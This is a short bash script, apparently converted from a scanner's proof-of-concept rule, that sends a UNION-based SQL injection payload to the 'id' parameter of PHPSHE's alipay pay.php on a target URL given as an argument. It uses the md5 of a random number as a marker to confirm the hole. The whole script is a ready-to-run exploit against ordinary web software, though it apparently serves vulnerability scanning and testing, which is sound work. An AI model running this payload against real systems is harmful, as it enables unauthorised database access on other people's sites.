#!/bin/bash
# Converted from pocs\phpshe-sqli.yml

rand=$(( $RANDOM % (210000000 - 200000000) + 200000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/include/plugin/payment/alipay/pay.php?id=pay`%20where%201=1%20union%20select%201,2,CONCAT%28md5($rand)%29,4,5,6,7,8,9,10,11,12%23_"
